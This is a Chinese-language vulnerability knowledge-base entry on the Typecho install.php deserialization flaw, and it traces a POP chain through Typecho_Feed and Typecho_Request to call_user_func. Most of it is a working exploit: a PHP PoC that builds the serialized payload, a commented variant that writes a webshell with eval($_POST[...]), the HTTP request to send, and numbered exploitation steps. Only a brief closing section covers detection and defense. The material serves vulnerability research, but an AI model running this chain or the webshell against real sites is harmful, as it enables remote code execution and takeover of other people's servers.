---
id: web-php-deser-typecho-install-cookie-feed-request-call-user-func
title: Typecho install.php 反序列化：__typecho_config→Db→Feed.__toString→Request.__get→call_user_func
type: scenario
domain: web
path: web/php/deserialization
technique: typecho-install-config-unserialize-feed-request-call-user-func
tags:
- php
- deserialization
- typecho
- pop-chain
- magic-method
- call-user-func
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: 2017-10-24 之前的所有版本（原文）
verification:
  verified_by: verifier-V922
  verified_at: '2026-11-17T19:48:09+08:00'
  notes: 已对照原文与16张图核对：影响范围'2017年10月24日之前的所有版本'原文明确（第7行），affected_versions 已按原文设置；Cookie::get 取 __typecho_config（Cookie 优先、其次 POST）、Db::__construct 字符串拼接触发 __toString、Feed::__toString 的 $item['author']->screenName、Request::__get/get/applyFilter/call_user_func、ob_start/ob_end_clean 与写 shell.php 落盘（图16）均与原文一致。修正前置检查表述：图12 显示 finish 仅在已存在 config.inc.php 且无会话时必需，Referer host（含非80端口）需与 HTTP_HOST 一致，原稿按原文简化说法改写为精确描述。PoC 中 screenName 拼写已用最终 PoC 的正确写法。未在本机执行。
url: /docs/web/php/deserialization/web-php-deser-typecho-install-cookie-feed-request-call-user-func/
draft: false
kb_aliases:
- Typecho 反序列化
- __typecho_config 反序列化
- Typecho install.php RCE
- Typecho_Cookie Typecho_Db Typecho_Feed Typecho_Request
- call_user_func 反序列化链
---

## 一句话结论

Typecho 的 `install.php` 会 `unserialize(base64_decode(Typecho_Cookie::get('__typecho_config')))`；把 `adapter` 设为 `Typecho_Feed` 对象触发 `__toString`，其 `_items[0]['author']->screenName` 访问不存在的属性触发 `Typecho_Request::__get`，再经 `get→applyFilter→call_user_func` 执行任意函数，构造 `assert`/`file_put_contents` 即可 RCE 或直接写 webshell。

## 原理

- 入口：`install.php` 取 `__typecho_config`（Cookie 或 POST），base64 解码后 `unserialize`，得到 `$config`；随后 `new Typecho_Db($config['adapter'], $config['prefix'])`。
- `Typecho_Db::__construct($adapterName, $prefix)` 对 `$adapterName` 做字符串替换/拼接（`str_replace` 等），当 `adapterName` 是对象时自动调用其 `__toString()`。
- 可控对象选 `Typecho_Feed`：其 `__toString()` 遍历私有 `$_items`，在 RSS 分支执行 `$item['author']->screenName`；`author` 与 `_items` 均可由反序列化数据控制。
- 把 `author` 设为 `Typecho_Request` 对象：访问不存在的 `screenName` 属性触发 `__get($key)`，其实现 `return $this->get($key);`。
- `Typecho_Request::get()` 从私有 `$_params` 取值（`_params` 可控），随后若 `_filter` 非空则 `applyFilter($value)`；`applyFilter` 中 `call_user_func($filter, $value)` 的 filter 与 value 都来自对象私有属性，完全可控。
- 因此 `_filter[0]='assert'`、`_params['screenName']='phpinfo()'` 或写文件代码，即可在反序列化过程中执行任意 PHP 函数/代码。
- install.php 的干扰：开头 `ob_start()` 缓冲输出，异常路径会 `ob_end_clean()` 清空缓冲；要看到函数输出，需让脚本在清理前退出（如制造报错/利用循环中后续 filter 触发 exit），或干脆不依赖回显，用 `file_put_contents` 写 webshell（即使页面回 500，文件也已落盘）。
- 前置检查（图 12）：① 若 `!isset($_GET['finish'])` 且站点已存在 `config.inc.php` 且无 typecho 会话，直接 exit；② 请求带 GET/POST 时 `Referer` 必须存在，且其 host（非 80 端口时附 `:port`）要与 `HTTP_HOST` 完全一致，否则 exit。原文简化为“finish 参数不为空 + Referer 为本站”。

## 触发条件

- Typecho 版本在 2017-10-24 之前（原文影响范围），`install.php` 仍存在且可访问（未安装完成或安装后未删除）。
- PHP 允许 `call_user_func` 调用目标函数（`assert` 字符串回调在 PHP 5/7 可用，PHP 8 已移除 assert 字符串执行，可改用 `file_put_contents` 等普通函数）。
- 能向 `__typecho_config` 传参（Cookie 或 POST）并控制 `finish`、`Referer`。

## 利用步骤

1. 确认 `install.php` 可访问，且服务器存在目标 Typecho 类（Typecho_Feed、Typecho_Request 等）。
2. 构造 `Typecho_Request`：`_filter[0]='phpinfo'` 或 `assert`，`_params['screenName']` 为要执行的函数参数或代码。
3. 构造 `Typecho_Feed`：`_type=RSS2`，`_items[0]['author']=Request 对象`（可补 link/title/date 等字段）。
4. 构造数组：`['host'=>..., 'adapter'=>Feed 对象, 'prefix'=>'typecho_']`，`serialize` 后 `base64_encode` 并 urlencode。
5. 向 `install.php?finish=1` 发送 POST/Cookie：`__typecho_config=<payload>`，`Referer` 设为同站地址。
6. 观察回显（phpinfo/报错）或检查 webshell 是否写入；页面 500 不代表失败，写文件的副作用仍会执行（原文截图 shell.php 成功生成）。

## PoC

```php
<?php
class Typecho_Request {
    private $_params = array();
    private $_filter = array();
    public function __construct() {
        $this->_filter[0] = 'assert';
        $this->_params['screenName'] = 'phpinfo()';
        // 或写 webshell：
        // $this->_params['screenName'] = 'file_put_contents("shell.php", "<?php @eval(\\$_POST[w0s1np]); ?>")';
    }
}
class Typecho_Feed {
    const RSS2 = 'RSS 2.0';
    private $_type;
    private $_items = array();
    public function __construct() {
        $this->_type = self::RSS2;
        $this->_items[0] = array('author' => new Typecho_Request());
    }
}
$poc = array(
    'adapter' => new Typecho_Feed(),
    'prefix'  => 'typecho_'
);
echo urlencode(base64_encode(serialize($poc)));
```

```http
POST /install.php?finish=1 HTTP/1.1
Host: target
Referer: http://target/install.php
Content-Type: application/x-www-form-urlencoded

__typecho_config=<urlencode(base64(serialize(poc)))>
```

```text
链：install.php unserialize -> Typecho_Db::__construct(adapter) -> Typecho_Feed::__toString
     -> $item['author']->screenName -> Typecho_Request::__get -> get -> applyFilter
     -> call_user_func(_filter, _params['screenName'])
```

## 变体与关联

- 不依赖回显：`file_put_contents`/`fputs` 写 webshell；或在 filter 数组里安排第二个回调使循环后代码走到 exit，从而保住 ob 缓冲并回显。
- `_filter[0]='phpinfo'`、`_params['screenName']=-1` 可让报错强制退出并输出缓冲（原文第二种 PoC）。
- 其他 `__toString` 类（只要内部访问可控属性并触发 `__get`/`__call`）都可替换 Typecho_Feed；其他含危险方法的 `__get` 类也可替换 Typecho_Request。
- 与 [[web-php-deserialization-call-tostring-set-get-variable-variable-file-read]] 同属“__toString→__get 串联”家族，但本链最终 sink 是 call_user_func。

## 检测与防御

- 删除或禁用 `install.php`（安装完成后必须移除），限制其访问来源。
- 升级 Typecho 到修复版本；不要把 Cookie/请求数据直接 `unserialize`，需要时使用 JSON 与签名校验。
- WAF/日志监控 `__typecho_config` 参数、install.php 的 POST 请求与异常 base64 序列化数据；对 PHP 进程写 webshell 行为与 `call_user_func` 异常调用做告警。
- PHP 侧禁用危险回调（disable_functions 限制 assert/file_put_contents 等业务不需要的函数），并限制 Web 目录写权限。
